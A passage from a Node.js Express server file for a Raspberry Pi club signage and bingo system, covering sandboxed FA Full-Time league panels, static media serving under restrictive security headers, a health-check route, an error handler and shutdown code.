      const playlist = findOr404(data().playlists, req.params.playlistId, 'Playlist');
      res.set('Cache-Control', 'no-store').json(buildManifest(playlist, null));
    })
  );

  app.use('/api', api);
  app.use('/api', (req, res) => res.status(404).json({ error: 'Not found' }));

  // ---------- FA Full-Time panels ----------
  // One panel of a league slide, as its own document. Open on the LAN like the
  // player and /media: it is a county league table, and a screen has no login.
  //
  // The snippet is parsed again here rather than trusted from db.json, and the
  // document goes out under a CSP that names Full-Time and applies `sandbox`,
  // so the FA's script renders a table in an opaque origin and never sees the
  // dashboard's cookie. See lib/fulltime.js.
  app.get('/league/:assetId/:panel', (req, res) => {
    const index = Number(req.params.panel);
    const asset = data().assets.find((a) => a.id === req.params.assetId && a.type === 'league');
    const panels = (asset && asset.content && asset.content.panels) || [];
    const panel = Number.isInteger(index) && index >= 0 ? panels[index] : null;
    if (!panel) return res.status(404).type('text/plain').send('No such league panel');
    let nodes;
    try {
      nodes = fulltime.parseSnippet(panel.snippet);
    } catch (err) {
      // Saving validates the same snippet, so reaching here means db.json was
      // changed outside the dashboard. Say so on the screen rather than framing it.
      (opts.log || console.error)(`[league] ${asset.id}/${index}: ${err.message}`);
      return res.status(422).type('text/plain').send('This league panel is not a usable Full-Time snippet');
    }
    res.set({
      'Content-Security-Policy': fulltime.EMBED_CSP,
      'X-Frame-Options': 'SAMEORIGIN',
      // Full-Time may well check who is embedding its snippet, so let it see
      // the Pi's origin — just the origin, never the path.
      'Referrer-Policy': 'strict-origin-when-cross-origin',
      'Cache-Control': 'no-store',
    });
    res.type('html').send(fulltime.embedDocument(nodes, { zoom: asset.content.zoom }));
  });

  // ---------- Static ----------
  app.use(
    '/media',
    express.static(mediaDir, {
      immutable: true,
      maxAge: '365d',
      index: false,
      dotfiles: 'deny',
      setHeaders(res) {
        // Uploaded files (incl. SVG) can never run script in our origin.
        res.set('Content-Security-Policy', "default-src 'none'; img-src 'self'; media-src 'self'; style-src 'unsafe-inline'; sandbox");
      },
    })
  );
  app.use('/shared', express.static(path.join(PUBLIC_DIR, 'shared'), { maxAge: 0 }));
  app.use('/player', express.static(path.join(PUBLIC_DIR, 'player'), { maxAge: 0 }));
  // Bingo on a phone. Everything the page loads lives under /play/: the guest
  // portal forwards that path and /api/play/, and nothing else.
  app.use('/play', express.static(path.join(PUBLIC_DIR, 'play'), { maxAge: 0 }));
  app.use('/bingo-screen', express.static(path.join(PUBLIC_DIR, 'bingo-screen'), { maxAge: 0 }));
  app.use('/admin', express.static(path.join(PUBLIC_DIR, 'admin'), { maxAge: 0 }));
  app.use('/portal-assets', express.static(path.join(PUBLIC_DIR, 'portal'), { maxAge: 0 }));
  app.get('/favicon.svg', (req, res) => res.sendFile(path.join(PUBLIC_DIR, 'shared', 'favicon.svg')));
  app.get('/', (req, res) => res.redirect('/admin/'));
  /* Still a liveness check — always 200, `ok` always true — with the few
     numbers a watcher off the card needs to see trouble coming. lib/health.js
     says what is in it and what is deliberately left out. `no-store` because a
     monitor reading a cached body would report a fault that has been fixed, or
     miss one that has just started.

     Who can reach this. On a card running the guest portal, the one rule that
     keeps guests off it is the **default drop at the end of the `input` chain**
     in deploy/portal/portal-apply.sh: guests get DHCP, DNS, ping and the portal
     port, and everything else from `br-guest` to this Pi is dropped. If you are
     tidying that chain's accept list, that last `drop` is load-bearing for this
     route. (The RFC1918 drop in the `forward` chain is *not* — that governs
     traffic routed through the Pi to other hosts, and a request addressed to
     the Pi itself never reaches `forward`.) Port 80 is separately DNAT'd to the
     portal in `prerouting`, so it cannot land here either.

     Two limits on that, both deployment assumptions rather than anything the
     code enforces: a card with no guest portal has no such ruleset at all, so
     this route is open to whatever network the Pi is plugged into — a shared
     venue network, say. That is why health.js keeps the body to things that are
     safe for a stranger on the same wire, not merely for a club member. */
  const health = createHealth({
    version: pkg.version,
    dataDir,
    screens: () => {
      const list = data().screens;
      return { total: list.length, online: list.reduce((n, s) => n + (isOnline(s) ? 1 : 0), 0) };
    },
    osUpdate: () => osUpdateView(dataDir),
    // So a test can stand the real route up against a full card; the route
    // keeping its 200 is the whole point and it is only breakable here.
    statfs: opts.statfs,
    // Same again for memory. Without this the route's own tests assert about
    // whatever machine they run on, so `warnings` is empty on an idle CI runner
    // and holds `memory-low` on a busy one.
    meminfo: opts.meminfo,
  });
  app.get('/healthz', (req, res) => res.set('Cache-Control', 'no-store').json(health()));

  // ---------- Errors ----------
  // eslint-disable-next-line no-unused-vars
  app.use((err, req, res, _next) => {
    const status = err.status || err.statusCode || 500;
    if (status >= 500) console.error(err);
    if (res.headersSent) return res.end();
    const message = status >= 500 ? 'Something went wrong' : err.type === 'entity.parse.failed' ? 'Invalid JSON' : err.message;
    res.status(status).json({ error: message });
  });

  const close = () => {
    feeds.close();
    hub.close();
    playHub.close();
    bingoMode.close();
    store.flush();
    return audit.close();
  };

  // On every start, not only when the settings are saved: the portal cannot
  // read db.json, so after an upgrade or a restore this is what gives it the
  // club's name, terms and logo. Last, because it reads the settings helpers
  // defined above.
  publishPortalSettings();

  return { app, store, hub, feeds, sports: feeds, close, dataDir };
}

module.exports = { createApp, MEDIA_TYPES, ASSET_TYPES };
